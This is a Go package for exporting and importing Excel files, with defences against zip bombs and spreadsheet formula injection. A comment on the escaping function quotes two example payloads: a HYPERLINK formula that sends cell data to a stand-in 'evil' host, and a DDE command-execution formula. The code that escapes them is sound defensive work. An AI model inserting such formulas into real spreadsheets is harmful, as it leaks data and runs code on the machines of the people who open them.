package excel

import (
	"fmt"
	"io"
	"reflect"
	"regexp"
	"strconv"
	"strings"
	"time"

	"github.com/xuri/excelize/v2"
)

// ColumnDef 定义导出列
type ColumnDef struct {
	Header string  // 表头名称
	Field  string  // 结构体字段名（支持嵌套用 . 分隔）
	Width  float64 // 列宽
}

// Export 将结构体切片导出为 Excel
func Export[T any](data []T, columns []ColumnDef, sheetName string) (*excelize.File, error) {
	f := excelize.NewFile()

	sheetName = safeSheetName(sheetName)

	index, err := f.NewSheet(sheetName)
	if err != nil {
		return nil, err
	}
	f.SetActiveSheet(index)
	if sheetName != "Sheet1" {
		f.DeleteSheet("Sheet1")
	}

	headerStyle, _ := f.NewStyle(&excelize.Style{
		Font:      &excelize.Font{Bold: true},
		Alignment: &excelize.Alignment{Horizontal: "center"},
	})
	for i, col := range columns {
		cell, _ := excelize.CoordinatesToCellName(i+1, 1)
		f.SetCellValue(sheetName, cell, escapeFormula(col.Header))
		f.SetCellStyle(sheetName, cell, cell, headerStyle)
		if col.Width > 0 {
			colName, _ := excelize.ColumnNumberToName(i + 1)
			f.SetColWidth(sheetName, colName, colName, col.Width)
		}
	}

	for rowIdx, item := range data {
		val := reflect.ValueOf(item)
		if val.Kind() == reflect.Ptr {
			val = val.Elem()
		}
		for colIdx, col := range columns {
			cell, _ := excelize.CoordinatesToCellName(colIdx+1, rowIdx+2)
			fieldVal := escapeFormula(getFieldValue(val, col.Field))
			f.SetCellValue(sheetName, cell, fieldVal)
		}
	}

	return f, nil
}

// MapRowSource 逐行产出待导出数据。实现方对每一行调用一次 emit；
// emit 返回错误（写盘失败）时应立刻中止并把错误原样返回。
type MapRowSource func(emit func(row map[string]any) error) error

// ExportMaps 将 map 切片导出为 Excel（用于动态/模板驱动的导出）。
//
// 数据已经全在内存里时用它；行数由数据库分批喂进来的场景用 StreamExportMaps，
// 不要为了调用它先把全部行攒成一个大切片。
func ExportMaps(data []map[string]any, columns []ColumnDef, sheetName string) (*excelize.File, error) {
	return StreamExportMaps(func(emit func(map[string]any) error) error {
		for _, row := range data {
			if err := emit(row); err != nil {
				return err
			}
		}
		return nil
	}, columns, sheetName)
}

// StreamExportMaps 边取边写地导出 map 行。
//
// 与 ExportMaps 的差别只在**内存曲线**：ExportMaps 要求调用方先把所有行攒成
// 一个 []map[string]any，5 万行 × 20 列的导出光这个切片就是几百 MB
// （每个 map 本身还有 header 开销），而 excelize 的普通写入器又会把整张表的
// 单元格对象再在内存里存一份 —— 两份叠加，一个导出请求就能把进程打到 OOM，
// 而且并发两个就翻倍。
//
// StreamWriter 把行直接序列化进磁盘上的临时文件，内存里只留当前这一行，
// 峰值不随行数线性增长。代价是必须**按行号递增**写、且列宽要在写行之前设好，
// 所以这里不接受切片而是一个逐行产出的回调。
//
// 公式转义（escapeFormula）与数值单元格判定（cellValue）与非流式路径完全一致：
// 走的是同一个 cellValue，导出内容不因换了写入器而改变。
func StreamExportMaps(rows MapRowSource, columns []ColumnDef, sheetName string) (*excelize.File, error) {
	f := excelize.NewFile()

	sheetName = safeSheetName(sheetName)

	index, err := f.NewSheet(sheetName)
	if err != nil {
		_ = f.Close()
		return nil, err
	}
	f.SetActiveSheet(index)
	if sheetName != "Sheet1" {
		if err := f.DeleteSheet("Sheet1"); err != nil {
			_ = f.Close()
			return nil, err
		}
	}

	headerStyle, err := f.NewStyle(&excelize.Style{
		Font:      &excelize.Font{Bold: true},
		Alignment: &excelize.Alignment{Horizontal: "center"},
	})
	if err != nil {
		_ = f.Close()
		return nil, err
	}

	sw, err := f.NewStreamWriter(sheetName)
	if err != nil {
		_ = f.Close()
		return nil, err
	}

	// 列宽必须先于任何 SetRow：StreamWriter 是顺序写 XML 的，
	// <cols> 段一旦被行数据挤到后面，excelize 会直接报错。
	for i, col := range columns {
		if col.Width > 0 {
			if err := sw.SetColWidth(i+1, i+1, col.Width); err != nil {
				_ = f.Close()
				return nil, err
			}
		}
	}

	header := make([]any, len(columns))
	for i, col := range columns {
		header[i] = excelize.Cell{StyleID: headerStyle, Value: escapeFormula(col.Header)}
	}
	if err := sw.SetRow("A1", header); err != nil {
		_ = f.Close()
		return nil, err
	}

	// 整个导出只用这一个行缓冲：SetRow 当场就把值序列化写出去了，
	// 不持有这个切片，复用它是安全的，也是"内存不随行数增长"的关键。
	buf := make([]any, len(columns))
	rowNum := 2
	emit := func(row map[string]any) error {
		for i, col := range columns {
			if val, ok := row[col.Field]; ok && val != nil {
				buf[i] = cellValue(val)
			} else {
				// 显式清零：buf 是复用的，不清的话上一行的值会渗进这一行的空单元格。
				buf[i] = nil
			}
		}
		cell, err := excelize.CoordinatesToCellName(1, rowNum)
		if err != nil {
			return err
		}
		if err := sw.SetRow(cell, buf); err != nil {
			return err
		}
		rowNum++
		return nil
	}

	if rows != nil {
		if err := rows(emit); err != nil {
			_ = f.Close()
			return nil, err
		}
	}
	// Flush 之后 StreamWriter 不能再写。不 Flush 的话临时文件里的行根本不会
	// 并进工作表，导出的是一张只有表头的空表。
	if err := sw.Flush(); err != nil {
		_ = f.Close()
		return nil, err
	}

	return f, nil
}

// 解压上限。xlsx 是 zip：几百 KB 的上传可以解出几个 GB 的 XML（zip bomb），
// excelize 默认的 UnzipSizeLimit 是 16GB —— 等于没有上限。
const (
	// unzipSizeLimit 单个工作簿解压后的总字节上限。
	// 本仓的导入文件上限是 8MB（见 data_transfer_service.importFileWant），
	// 正常表格的压缩比撑死几十倍，256MB 已经很宽松。
	unzipSizeLimit = 256 << 20
	// unzipXMLSizeLimit 单张工作表 XML 留在**内存**里的上限，超出部分
	// excelize 会落到临时文件。它约束的是内存峰值，不是能不能读。
	unzipXMLSizeLimit = 16 << 20
)

// openOptions 打开工作簿时统一带上解压上限。
func openOptions() excelize.Options {
	return excelize.Options{
		UnzipSizeLimit:    unzipSizeLimit,
		UnzipXMLSizeLimit: unzipXMLSizeLimit,
	}
}

// ParseExcel 解析上传的 Excel 文件并返回行数据（不限行数）。
func ParseExcel(reader io.Reader, sheetName string) ([][]string, error) {
	return ParseExcelLimit(reader, sheetName, 0)
}

// ParseExcelLimit 逐行读，最多返回 maxRows 行（含表头）；maxRows <= 0 表示不限。
//
// 为什么必须有这个版本：GetRows 会把**整张表**一次性物化成 [][]string 再返回，
// 调用方的"最多导入 N 行"检查发生在物化之后 —— 内存已经吃完了，判断得再早也没用。
// 一个高度压缩的 xlsx 解出几百万行是 zip bomb 的表格形态，压缩包本身可能只有几百 KB，
// 过得了文件大小那道闸。
//
// 调用方要判断"是否超限"，传 maxRows = 上限+1：拿回来的行数超过上限就说明还有更多，
// 此时应当拒绝而不是截断 —— 截断会让用户以为导完了，实际少了一半数据。
func ParseExcelLimit(reader io.Reader, sheetName string, maxRows int) ([][]string, error) {
	f, err := excelize.OpenReader(reader, openOptions())
	if err != nil {
		return nil, fmt.Errorf("打开 Excel 失败: %w", err)
	}
	defer f.Close()

	if sheetName == "" {
		sheetName = f.GetSheetName(0)
	}

	rows, err := f.Rows(sheetName)
	if err != nil {
		return nil, fmt.Errorf("读取工作表失败: %w", err)
	}
	defer rows.Close()

	out := [][]string{}
	for rows.Next() {
		if maxRows > 0 && len(out) >= maxRows {
			break // 到量就停：后面的行连解都不解
		}
		cols, err := rows.Columns()
		if err != nil {
			return nil, fmt.Errorf("读取工作表失败: %w", err)
		}
		out = append(out, cols)
	}
	if err := rows.Error(); err != nil {
		return nil, fmt.Errorf("读取工作表失败: %w", err)
	}
	return out, nil
}

// Import 从 Excel 读取器解析数据
// mapping: Excel 列索引(1-based) -> 结构体字段名
func Import[T any](reader io.Reader, mapping map[int]string, sheetName string) (*ImportResult[T], error) {
	f, err := excelize.OpenReader(reader, openOptions())
	if err != nil {
		return nil, fmt.Errorf("打开 Excel 失败: %w", err)
	}
	defer f.Close()

	if sheetName == "" {
		sheetName = f.GetSheetName(0)
	}

	rows, err := f.GetRows(sheetName)
	if err != nil {
		return nil, fmt.Errorf("读取工作表失败: %w", err)
	}

	result := &ImportResult[T]{}

	for rowIdx, row := range rows {
		if rowIdx == 0 {
			continue
		}

		var item T
		val := reflect.ValueOf(&item).Elem()

		for colIdx, fieldName := range mapping {
			if colIdx-1 >= len(row) {
				continue
			}
			cellValue := row[colIdx-1]
			field := val.FieldByName(fieldName)
			if !field.IsValid() || !field.CanSet() {
				continue
			}
			if err := setFieldFromString(field, cellValue); err != nil {
				result.Errors = append(result.Errors,
					fmt.Sprintf("第 %d 行, 列 %d: %v", rowIdx+1, colIdx, err))
				continue
			}
		}

		result.Data = append(result.Data, item)
	}

	return result, nil
}

// ImportResult 导入结果
type ImportResult[T any] struct {
	Data   []T      // 成功解析的数据
	Errors []string // 错误信息（行号 + 原因）
}

// WriteToWriter 将 Excel 文件写入 io.Writer
func WriteToWriter(f *excelize.File, w io.Writer) error {
	_, err := f.WriteTo(w)
	return err
}

// getFieldValue 获取结构体字段值（支持嵌套字段）
func getFieldValue(val reflect.Value, field string) any {
	parts := strings.Split(field, ".")
	for _, part := range parts {
		if val.Kind() == reflect.Ptr {
			if val.IsNil() {
				return ""
			}
			val = val.Elem()
		}
		if val.Kind() != reflect.Struct {
			return ""
		}
		val = val.FieldByName(part)
		if !val.IsValid() {
			return ""
		}
	}
	return val.Interface()
}

// setFieldFromString 将字符串值设置到结构体字段
func setFieldFromString(field reflect.Value, value string) error {
	switch field.Kind() {
	case reflect.String:
		field.SetString(value)
	case reflect.Int, reflect.Int8, reflect.Int16, reflect.Int32, reflect.Int64:
		// 用 strconv 而不是 fmt.Sscan：Sscan 在空白处停下并**忽略剩余内容**，
		// "12abc"、"3 4" 都会被当成 12/3 静默接受，一次导入就能把脏数据洗进库里。
		// strconv 要求整个串都是合法数字，不合法就报错让调用方看见这一行。
		n, err := strconv.ParseInt(strings.TrimSpace(value), 10, 64)
		if err != nil {
			return err
		}
		if field.OverflowInt(n) {
			return fmt.Errorf("数值 %s 超出 %s 的取值范围", value, field.Type().String())
		}
		field.SetInt(n)
	case reflect.Float32, reflect.Float64:
		fv, err := strconv.ParseFloat(strings.TrimSpace(value), 64)
		if err != nil {
			return err
		}
		if field.OverflowFloat(fv) {
			return fmt.Errorf("数值 %s 超出 %s 的取值范围", value, field.Type().String())
		}
		field.SetFloat(fv)
	case reflect.Bool:
		field.SetBool(value == "true" || value == "1" || value == "是")
	default:
		return fmt.Errorf("不支持的类型: %s", field.Type().String())
	}
	return nil
}

// escapeFormula 防 CSV/Excel 公式注入。
//
// Excel/WPS/Numbers 打开表格时，以 = + - @ 开头的单元格会被当作**公式**求值，
// 而不是文本。导出的数据里混进用户填的 `=HYPERLINK("http://evil/?d="&A1,"点我")`
// 或 `=cmd|'/c calc'!A1` 这类内容，打开报表的那位同事就成了受害者——
// 数据从我们的库里出去，代码在他机器上跑。制表符/回车开头同样会被部分表格软件
// 当成前导公式判定的起点，一并处理。
//
// 处理方式是加一个前导单引号：Excel 认这个前缀为"强制按文本"，
// 显示时不会出现引号，也不改变数据本身的可读性。
func escapeFormula(v any) any {
	s, ok := v.(string)
	if !ok || s == "" {
		return v
	}
	switch s[0] {
	case '=', '+', '-', '@', '\t', '\r':
		// 纯数字不转义。负数（"-1250.00"）和带正号的数（"+3"）都以危险前缀开头，
		// 但它们根本不可能构成公式。加了引号的代价很实在：单元格变成文本，
		// 求和、排序、数据透视全部失效——一张导出的对账单就此没法算账。
		// ParseFloat 要求整串都是合法数字，"=1+1" 这类是过不去的。
		if _, err := strconv.ParseFloat(s, 64); err == nil {
			return s
		}
		return "'" + s
	}
	return s
}

// cellValue 决定一个值写进单元格时的**类型**。
//
// 原来是 escapeFormula(fmt.Sprintf("%v", val))：不管什么东西一律先拍成字符串，
// 于是每一个单元格都是文本。对导出报表来说这是致命的 ——
// 金额、数量、用量列全变成左对齐的文本，求和是 0、排序按字典序（"9" > "10"）、
// 数据透视直接不认这些列。财务拿到一张"看起来对、算起来全错"的表格，
// 而这种错不会报错，只会算出一个错的数。
//
// 判定刻意保守，只有**确定是数值**的才写成数字：
//   - Go 原生数值/布尔/时间：直接交给 excelize，它自己有对应的单元格类型；
//   - 字符串：必须是严格十进制（可选负号 + 无前导零 + 可选小数部分），
//     且有效数字不超过 15 位。
//
// 排除的都是"长得像数字但其实是标识"的情况，写成数字就毁了：
//   - 前导零（"007"、"0512"）—— 编号/区号，转数字后零没了；
//   - 超过 15 位有效数字 —— 超出 float64 精度，Excel 会四舍五入并显示成科学计数法，
//     一个 18 位的订单号变成 "2.02608E+17"；
//   - 科学计数法/十六进制/Inf/NaN（"1e5"、"0x1p-2"）—— strconv.ParseFloat 全都认，
//     但它们出现在导出数据里几乎一定是文本内容，不是数。
func cellValue(v any) any {
	switch x := v.(type) {
	case nil:
		return ""
	case int, int8, int16, int32, int64,
		uint, uint8, uint16, uint32, uint64,
		float32, float64, bool, time.Time:
		return x
	case string:
		if n, ok := decimalString(x); ok {
			return n
		}
		return escapeFormula(x)
	}
	return escapeFormula(fmt.Sprintf("%v", v))
}

// decimalStringRe 严格十进制：可选负号 + 无前导零的整数部分 + 可选小数部分。
var decimalStringRe = regexp.MustCompile(`^-?(0|[1-9][0-9]*)(\.[0-9]+)?$`)

// decimalString 判断字符串是否是可以安全写成数值单元格的十进制数。
func decimalString(s string) (float64, bool) {
	if s == "" || len(s) > 32 || !decimalStringRe.MatchString(s) {
		return 0, false
	}
	// 有效数字位数（去掉负号、小数点、以及纯小数的前导 0）不得超过 float64 能精确表示的 15 位
	digits := 0
	seenNonZero := false
	for _, r := range s {
		if r < '0' || r > '9' {
			continue
		}
		if r != '0' {
			seenNonZero = true
		}
		if seenNonZero {
			digits++
		}
	}
	if digits > 15 {
		return 0, false
	}
	n, err := strconv.ParseFloat(s, 64)
	if err != nil {
		return 0, false
	}
	return n, true
}

// safeSheetName 把任意字符串规整成合法的 xlsx 工作表名：
// 空 → Sheet1；去掉 Excel 禁止的 : \ / ? * [ ]；按 rune 截到 31 个字符（xlsx 硬上限，
// 超长 NewSheet 直接报错，导出接口会整体失败）。
func safeSheetName(name string) string {
	name = strings.TrimSpace(name)
	if name == "" {
		return "Sheet1"
	}
	name = strings.Map(func(r rune) rune {
		switch r {
		case ':', '\\', '/', '?', '*', '[', ']':
			return -1
		}
		return r
	}, name)
	if rs := []rune(name); len(rs) > 31 {
		name = string(rs[:31])
	}
	if name == "" {
		return "Sheet1"
	}
	return name
}
